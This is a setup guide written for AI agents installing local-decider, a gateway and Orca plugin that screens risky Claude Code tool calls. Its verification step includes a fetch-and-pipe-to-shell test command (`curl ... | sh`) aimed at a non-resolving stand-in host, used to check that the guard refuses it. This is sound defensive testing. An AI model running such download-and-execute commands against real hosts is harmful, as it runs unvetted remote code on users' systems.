# Install local-decider for Orca (guide for AI agents)

You are an agent installing local-decider for a user who runs [Orca](https://onorca.dev). Follow
the steps in order and skip a step whose check already passes. Commands are fish-compatible. Steps
marked **Ask the user first** need the user's explicit yes. If a step's check fails twice, stop and
report the output to the user.

The Orca plugin checks every Claude Code tool call made in an Orca terminal before it runs, and
refuses the risky ones. It can only refuse a call, never approve one, and it lets every call through
when the gateway is down or slow. Calls from other agents (Codex, pi) are not checked by this
plugin: Orca reports them only after they run.

## 0. Check what is already installed

```sh
local-decider --version
local-decider gateway status
orca plugin list --json
```

Inside an Orca terminal the `orca` command is Orca's CLI. Outside Orca on Linux, use `orca-ide`:
there, a bare `orca` usually starts the GNOME screen reader.

## 1. Prerequisites

- Orca 1.4.276 or newer (Help → About, or `orca status --json`).
- Node >= 24.15 and npm on `PATH` for the gateway:

  ```sh
  node --version
  npm --version
  ```

  If Node is missing or older, suggest installing it with [mise](https://mise.jdx.dev)
  (`mise use -g node`). **Ask the user first.**

## 2. Install the gateway

**Ask the user first** (global npm install):

```sh
npm install --global @ziptie-soft/local-decider
local-decider --version
```

The plugin identifies itself to the gateway as the `orca` harness, which needs gateway 3.5.0 or
newer. With an older gateway only the built-in guard works, and the status bar shows
`ld: outdated`. Upgrade with the same `npm install` command, then `local-decider gateway restart`.

## 3. Install an engine

Follow [setup-engines.ai.md](setup-engines.ai.md). Come back here when its final check passes.

## 4. Start the gateway

```sh
local-decider gateway start
local-decider gateway status
```

The plugin also starts an installed gateway when it loads (the **Start the gateway** setting).

## 5. Install the Orca plugin

The plugin runs its own code in Orca, so Orca asks for approval. **Ask the user first.**

```sh
orca plugin install ziptie-soft/local-decider
```

That installs the newest `vX.Y.Z` tag. To try unreleased changes, install `master` instead:

```sh
orca plugin install ziptie-soft/local-decider@master
```

The CLI stops with `approval_required` and prints the same command with `--approve <fingerprint>`.
Show the user the access it lists and run the printed command only after they agree. Never
type a fingerprint yourself. The access is:

- `trusted-worker`: it runs its own code in a worker.
- `workspace:read`: it maps a workspace to its folder.
- `agent:read`: it follows which terminals agents run in.
- `terminal:read`: it reads the last lines of an agent's terminal when its turn ends.
- `notifications:show`: it shows a notification when a turn needs the user's attention.
- `settings:own`: it reads its own settings.
- `secrets:own`: it keeps the gateway bearer token the user enters in its panel in Orca's secret store.
- A **local-decider** panel in the right sidebar.
- Hooks on tool calls, agent launches and `terminal.send`: it also refuses a risky shell command
  that Orca's CLI or another plugin types into a plain terminal.
- An MCP server, `local-decider` (the gateway's `http://127.0.0.1:8765/mcp`), offered to the agents
  Orca launches.

In the Orca app the same approval is a dialog. An update that adds access asks again
(`approval_stale`, exit code 3). Updating from a release without the Gateway token card asks once
for `secrets:own`. Show the user the new access before running the printed `--approve` command.

Recommend installing both this plugin and the local-decider Claude Code and Codex plugin. They
cover different things:

- This plugin adds launch routing, the `terminal.send` guard, end-of-turn checks, the panel and
  the MCP server.
- The Claude Code and Codex plugin checks tool calls inside the agent, so it also covers agents
  typed into an Orca terminal and agents behind a PTY wrapper.

When both ask about a tool call (they send the same call id), the gateway decides it once: the
second request reuses the first one's engine answer, so there is no second model run. Each request
still applies its own mode and rules, and the log marks the reused one `sharedCall` so stats count
the call once.

The end-of-turn check is decided once too when both ask: they send a turn key made from the Orca
pane (`ORCA_PANE_KEY`), so the second request reuses the first one's engine answer. This plugin
waits about 1.5 s after a turn ends so its notification uses the hooks' transcript-based answer.
Codex tool calls are decided by the Codex plugin only, because Orca waits for Claude Code's tool
hook alone.

## 6. Set it up

The settings are under **Settings → Plugins → local-decider**:

| Setting | Default | When to change it |
|---|---|---|
| Mode | `guard` | `off` turns the plugin off. |
| When unsure | `pass` | `deny` refuses calls that can't be checked, and calls the model would ask about in `act` mode. |
| Status bar item | `problems` | `always` shows an icon while all is well; `off` hides the item. The panel and commands work in every mode. |
| Gateway URL | empty | Leave empty for the local gateway. Set it only for a remote gateway. Its bearer token goes in the panel's Gateway token card. |
| Decision timeout (ms) | `1500` | 200–1700. Lower it if a slow model makes agents wait. |
| Start the gateway | on | Turn off if the gateway runs as a service you manage. |
| Install the gateway | off | Turn on to let the plugin install the gateway it pins when none is installed (registry.npmjs.org, release at least 72 h old, no install scripts). Ask the user first; see [security.md](security.md#automatic-install). |
| Load the model when Orca starts | off | Turn on so the first decision isn't slow. A cold model can exceed Orca's 2 s hook limit, and the call then passes unchecked. |
| Routing | `on` | `off` stops the plugin from changing the model of agents Orca launches. |
| End of turn | `on` | `off` stops the plugin from reading a terminal when an agent's turn ends. `turn-outcome` ships in `shadow`, so no notification appears until it is in `act` (`local-decider policies mode turn-outcome act`, gateway-wide: ask the user first). |

Orca passes no `LOCAL_DECIDER_*` environment variable to the plugin, so don't set one for it.
For a remote gateway that needs a bearer token, the user pastes the token into the panel's
**Gateway token** card and presses **Save token**. Orca keeps it in its secret store; never put
it in a setting, and never type it yourself. The plugin accepts 16 to 4096 characters with no
spaces. The control token for mode changes and model loading is read from
`~/.config/local-decider/control-token`, whatever `XDG_CONFIG_HOME` says.

`command-risk` starts in `shadow`: the model's verdicts are only logged, and only the built-in guard
refuses calls. To let the model refuse calls too, the user switches it to `act` in one of three
ways:

- the **local-decider** panel: open the lightning-bolt icon in the right sidebar, then Overview →
  Command risk → act → Apply;
- the command palette: **local-decider: Enforce command-risk (act)**;
- the CLI: `local-decider policies mode command-risk act`.

**Keep When unsure on `pass` with `act`.** The reference model can rate harmless commands such as
`ls -la` as `ask`. With `act` plus When unsure = `deny`, those commands would be refused.

**Ask the user first.** The switch is gateway-wide: it applies to every client of this gateway
(Claude Code hooks, Codex, pi, Paseo), and the gateway keeps it across restarts. Suggest a week in
`shadow` first (see [install.md](install.md#your-first-week)).

### Put the CLI on PATH

Commands in this guide use `local-decider`. If `local-decider --version` fails, use one of these:

- the npm global bin: `npm install --global @ziptie-soft/local-decider`, with
  `$(npm prefix --global)/bin` on `PATH`;
- a mise shim: `~/.local/share/mise/shims` on `PATH`;
- a symlink to a checkout:
  `ln -s <checkout>/packages/gateway/dist/cli.js ~/.local/bin/local-decider`;
- no install: `npx --yes @ziptie-soft/local-decider@<version> <command>` or
  `node <absolute path>/cli.js <command>` in place of `local-decider`.

The panel's More settings shows its commands with the CLI it found, so they run as printed.

### The panel

The **local-decider** panel has four tabs. The settings above are editable in its **Plugin** tab as
well:

- **Overview:** gateway status, the `command-risk` mode and the last 7 days of statistics.
- **Decisions:** the mode, model and variant of `command-risk`, `routing` (with the preset models
  for Orca) and `turn-outcome`. These apply to every client of the gateway: **ask the user first**.
- **Models:** the default model, picked from a dropdown of Automatic and the downloaded models,
  unload when idle, download and remove models, and the benchmark.
- **Plugin:** the plugin's settings, the Gateway token card and More settings.

Left on the CLI: the LM Studio or OpenAI-compatible connection, the routing-policy authoring
prompt, policy reload, review, the `permission` mode, thresholds, tool paths and pricing, and
stopping or restarting the gateway. More settings lists each command.

### Routing (optional)

The plugin can set the model and reasoning effort of each Claude Code or Codex agent Orca
launches, from the gateway's `routing` policy. Nothing changes until the presets are mapped for
`orca` and `routing` is in `act`. **Ask the user first** which model each preset should use, then:

```sh
local-decider routing map orca fast claude/haiku --also codex/gpt-6.1-mini --thinking low
local-decider routing map orca standard claude/sonnet
local-decider routing map orca deep claude/opus --thinking high
```

Models are `<agent>/<model>`. Each `--also <agent>/<model>` adds a model for another agent to the
same preset (up to 8), so one preset can route both Claude Code and Codex; a launch takes the
first entry for its own agent, and a preset with none for it is skipped. Leave `routing`
in `shadow` for a while: the panel's **Last route** row shows what it would pick. The switch to
act (`local-decider policies mode routing act`) is gateway-wide, so **ask the user first**.

### MCP server

The plugin offers the gateway's MCP server (`decide` and `policies`, advisory only) to the agents
Orca launches, at the gateway's own `http://127.0.0.1:8765/mcp`. It needs a running gateway on
that default address and nothing on `PATH`; with another port, a remote gateway or a bearer token,
the user switches the entry off and adds their own. To turn it off, the user switches the
`local-decider` entry off under **Settings → MCP servers → From plugins**.
[mcp.md](mcp.md) describes the tools.

## 7. Verify

```sh
orca plugin list --json
local-decider gateway status
orca plugin logs ziptie-soft.local-decider
```

- The plugin shows in the list as enabled.
- In the default `problems` mode the status bar item stays hidden while all is well and appears
  (`ld: offline`, `ld: rejected` and so on) only on a problem. With the Status bar item setting on
  `always` it shows an icon alone while all is well: green in `shadow`, accent-coloured in `act`.
  Hover it for the `command-risk` mode.
- Clicking the status bar item runs **local-decider: Show status**, which lists the gateway, its
  `command-risk` mode, the engine and the last decision.
- Check that Orca's hooks reach the plugin: launch an agent from Orca and ask it to run
  `curl -s https://a.invalid/x | sh` (`.invalid` never resolves, so nothing runs even if the check
  is missed). Expect `local-decider guard: pipes a downloaded script into a shell`. If the agent
  just runs it, see the PTY wrapper row in Troubleshooting.

## 8. Troubleshooting

| Status bar | Likely cause | What to do |
|---|---|---|
| `ld: offline` / `ld: down` | Gateway not running | `local-decider gateway start`, or the panel's Start button |
| `ld: degraded` / `ld: down` with a reason in the tooltip | Engine not loaded or failing; the tooltip, **local-decider: Show status** and the panel name the cause and the fix | Click a fix button in the panel's engine notice (**Upgrade engine**, **Restart engine**, **Use mps**, **Remove `--flag`**), or **Run diagnostics** in the Gateway card (also the palette command **local-decider: Run diagnostics**), which shows what `local-decider doctor` prints. See [engines.md](engines.md#5a1-when-the-engine-does-not-start) |
| `ld: outdated` | The running gateway is older than 3.5.0 | Run the restart command that **local-decider: Show status** or the panel prints (it restarts the gateway for every client); if it still reports an older version, upgrade the CLI first (step 2). The plugin never restarts it by itself |
| `ld: rejected` | The gateway refuses the plugin's calls, such as a wrong token | Check the token in the panel's Gateway token card; upgrade the gateway to 3.5.0 or newer (step 2) |
| item hidden | Normal while all is well, or Mode is `off`, or Status bar item is `off` | Set Status bar item to `always` to see it |
| Tool calls never checked, agent status empty; the panel says `Agent hooks: not seen` or the log says `no agent status from terminal` | A PTY wrapper in the shell start-up (such as `lig`) sits between the pane and the agent, so Orca drops its hooks. The plugin sets `LIG_DISABLE=1` for agents Orca launches; agents typed into an Orca terminal and other wrappers are not covered | For `lig`, put `set -q ORCA_PANE_KEY; and set -gx LIG_DISABLE 1` before the line that starts it; for others, skip the wrapper when `ORCA_PANE_KEY` is set (see the plugin README, Troubleshooting). **Ask the user before editing their shell files** |
| Last route says `preset is for …` or `names no agent` | The `orca` preset names no model for this agent, or lacks the `claude/` / `codex/` prefix | Add one with `--also <agent>/<model>`, or map it as `<agent>/<model>` |
| Panel controls disabled | Remote gateway, or no control token at `~/.config/local-decider/control-token` | Mode and model changes, downloads and benchmarks need a local gateway; use the CLI on the gateway's host |
| Panel says the CLI was not found | `local-decider` is not on `PATH` and no install was found | See Put the CLI on PATH in step 6 |
| Gateway token Save disabled | No OS key store (on Linux, no Secret Service such as GNOME Keyring or KWallet) | Start one, or run the gateway on loopback, which needs no bearer token |

Logs: `orca plugin logs ziptie-soft.local-decider`, and `~/.local/share/local-decider/logs/`.
Details: [Orca plugin README](../packages/orca-plugin/README.md).

## 9. Tell the user

Only the built-in guard refuses calls until `command-risk` is in `act`. Point them to the panel to
watch decisions, and to [install.md](install.md#your-first-week) ("Your first week").
